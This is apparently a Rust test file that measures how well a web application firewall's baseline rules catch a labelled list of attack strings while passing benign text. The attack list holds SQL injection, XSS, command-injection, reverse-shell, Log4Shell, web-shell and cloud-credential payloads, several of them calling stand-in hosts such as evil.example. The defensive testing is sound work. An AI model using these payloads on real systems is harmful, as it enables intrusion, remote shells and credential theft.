//! Detection / false-positive check of rules/corus-baseline.conf on a labelled corpus.
//! Run with `cargo test --test baseline_corpus -- --nocapture` to see the report.
use corus::Waf;

const ATTACKS: &[&str] = &[
    // SQL injection
    "1' or '1'='1",
    "admin'--",
    "' OR 1=1--",
    "1 OR 1=1",
    "-1 UNION SELECT 1,2,3--",
    "1' UNION ALL SELECT NULL,username,password FROM users#",
    "1; DROP TABLE users--",
    "1' AND SLEEP(5)#",
    "1) AND pg_sleep(5)--",
    "'; WAITFOR DELAY '0:0:5'--",
    "1' AND extractvalue(1,concat(0x7e,version()))--",
    "1 AND updatexml(1,concat(0x7e,(SELECT user())),1)",
    "x' AND ascii(substring((SELECT database()),1,1))>64--",
    "1'/**/UNION/**/SELECT/**/password/**/FROM/**/users--",
    "1/*!50000UNION*//*!50000SELECT*/1,2",
    "1' ORDER BY 10--",
    "' UNION SELECT load_file('/etc/passwd')--",
    "1 AND 1=CONVERT(int,(SELECT @@version))",
    "'; EXEC xp_cmdshell('whoami')--",
    "1' AND (SELECT COUNT(*) FROM information_schema.tables)>0--",
    // XSS
    "<script>alert(1)</script>",
    "<img src=x onerror=alert(1)>",
    "<svg/onload=alert(1)>",
    "<body onload=alert(1)>",
    "<iframe src=\"javascript:alert(1)\"></iframe>",
    "<a href=\"jav&#x09;ascript:alert(1)\">x</a>",
    "<details open ontoggle=alert(1)>",
    "\"><script>alert(1)</script>",
    "' autofocus onfocus='alert(1)",
    "<div style=\"background:url(javascript:alert(1))\">",
    "{{constructor.constructor('alert(1)')()}}",
    "javascript:alert(document.domain)",
    "<math><mtext><table><mglyph><style><img src=x onerror=alert(1)>",
    "<input autofocus onfocus=alert(1)>",
    "<object data=\"data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==\">",
    // Path traversal / LFI / RFI
    "../../../../etc/passwd",
    "..%2f..%2f..%2fetc%2fpasswd",
    "....//....//etc/passwd",
    "..\\..\\windows\\win.ini",
    "/proc/self/environ",
    "php://filter/convert.base64-encode/resource=index.php",
    "http://10.1.2.3/shell.txt?",
    "file:///etc/passwd",
    "../../.env",
    // Remote command execution
    "; cat /etc/passwd",
    "| id",
    "`whoami`",
    "$(curl http://evil.example/x.sh|sh)",
    "&& wget http://evil.example/a",
    "; nc -e /bin/sh 203.0.113.5 4444",
    "bash -i >& /dev/tcp/203.0.113.5/4444 0>&1",
    ";${IFS}cat${IFS}/etc/passwd",
    "& cmd.exe /c dir",
    "| powershell -enc SQBFAFgA",
    // Log4Shell / Java / PHP / SSRF / NoSQL / injection
    "${jndi:ldap://evil.example/a}",
    "${${lower:j}ndi:ldap://evil.example/a}",
    "${${::-j}${::-n}${::-d}${::-i}:rmi://evil.example/a}",
    "${env:AWS_SECRET_ACCESS_KEY}",
    "%{#_memberAccess['allowStaticMethodAccess']=true}",
    "T(java.lang.Runtime).getRuntime().exec('id')",
    "rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcA",
    "<?php system($_GET['c']); ?>",
    "eval(base64_decode('ZWNobyAxOw=='))",
    "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
    "http://metadata.google.internal/computeMetadata/v1/",
    "x\r\nSet-Cookie: admin=1",
];

const BENIGN: &[&str] = &[
    "Ana Example",
    "rock'n'roll",
    "Don't stop me now",
    "maria.silva@example.com",
    "Tr0ub4dor&3",
    "how to select the best laptop for programming",
    "Tom and Jerry",
    "1 or 2 days",
    "Apt #4, 2nd floor",
    "Rua das Flores, 123 - São Paulo/SP",
    "+55 (11) 98765-4321",
    "R$ 1.234,56",
    "2026-12-16T02:20:00-03:00",
    "550e8400-e29b-41d4-a716-446655440000",
    "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0In0.dBjftJeZ4CVPmB92K27uhbUJU1p1r_wW1gFWFOEjXk",
    "https://www.example.com/products?id=42&ref=newsletter",
    "<b>bold</b> and <i>italic</i> text",
    "<p class=\"note\">Hello</p>",
    "1 + 1 = 2",
    "x < y and y > z",
    "50% off on all items!",
    "C# and F# developers",
    "I'd like to order by phone: (11) 5555-1234",
    "The union of two sets is a set",
    "We'll drop by tomorrow; see you!",
    "update: the delete button now works fine",
    "Please, select one option from the menu",
    "it's 5 o'clock",
    "SELECT is a great word to start a sentence",
    "Let me know if you're free -- I'll call you",
    "The cat sat on the mat",
    "report_final_v2.pdf",
    "photo-2026.jpeg",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/126.0 Safari/537.36",
    "😀 Ótimo produto, recomendo!",
    "Ação, pão, coração",
    "ZGVhZGJlZWY=",
    "a1b2c3d4e5f6",
    "user_name-01",
    "Great article! I didn't know that SQL UNION queries were so powerful.",
    "Read chapter 3 & 4 before Monday",
    "email me at john@doe.com or call",
    "Is 3 > 2? Yes!",
    "Item #1234 - Size: M",
    "first-name.last-name",
    "Q&A session at 10am",
    "My password is long and has symbols !@#$%^&*()",
    "Ping me on Slack",
    "cat lovers unite",
    "The idea is to echo the customer's needs",
    "Sleep well and see you tomorrow",
    "find the best deals",
    "env friendly packaging",
    "head office",
    "tail of the dog",
    "I use sed and awk at work daily",
    "Comprei 2 kg de café; chegou bem",
    "Order #98765 confirmed",
    "path/to/my/file.txt",
    "C:\\Users\\Ana\\Documents",
];

fn enc(s: &str) -> String {
    s.bytes()
        .map(|b| {
            if b.is_ascii_alphanumeric() || b"-_.~".contains(&b) {
                (b as char).to_string()
            } else {
                format!("%{b:02X}")
            }
        })
        .collect()
}

#[test]
fn baseline_detection_and_false_positives() {
    let w = Waf::from_file("rules/corus-baseline.conf").expect("baseline loads");
    let run = |v: &str| {
        let mut tx = w.new_transaction();
        tx.process_connection("198.51.100.7", 51000, "10.0.0.1", 443);
        tx.process_uri(format!("/search?q={}", enc(v)).as_bytes(), "GET", "HTTP/1.1");
        tx.add_request_header(b"Host", b"shop.example.com");
        tx.add_request_header(b"User-Agent", b"Mozilla/5.0 (X11; Linux x86_64) Firefox/133.0");
        let it = tx.process_request_headers().or_else(|| tx.process_request_body());
        (it, tx.matched_rules().iter().map(|m| m.id).collect::<Vec<_>>())
    };
    let mut missed = Vec::new();
    for a in ATTACKS {
        if run(a).0.is_none() {
            missed.push(*a);
        }
    }
    let mut fps = Vec::new();
    for b in BENIGN {
        let (it, ids) = run(b);
        if it.is_some() {
            fps.push((*b, ids));
        }
    }
    let det = 100.0 * (ATTACKS.len() - missed.len()) as f64 / ATTACKS.len() as f64;
    let fp = 100.0 * fps.len() as f64 / BENIGN.len() as f64;
    println!(
        "baseline: detection {det:.1}% ({}/{}), false positives {fp:.1}% ({}/{})",
        ATTACKS.len() - missed.len(),
        ATTACKS.len(),
        fps.len(),
        BENIGN.len()
    );
    for m in &missed {
        println!("  missed: {m}");
    }
    for (b, ids) in &fps {
        println!("  false positive: {b} -> {ids:?}");
    }
    // Scanner user agents are detected by header.
    let mut tx = w.new_transaction();
    tx.process_uri(b"/", "GET", "HTTP/1.1");
    tx.add_request_header(b"Host", b"x");
    tx.add_request_header(b"User-Agent", b"sqlmap/1.8.2#stable (https://sqlmap.org)");
    assert!(tx
        .process_request_headers()
        .or_else(|| tx.process_request_body())
        .is_some());
    assert!(det >= 95.0, "detection too low");
    assert!(fps.is_empty(), "false positives on benign corpus");
}
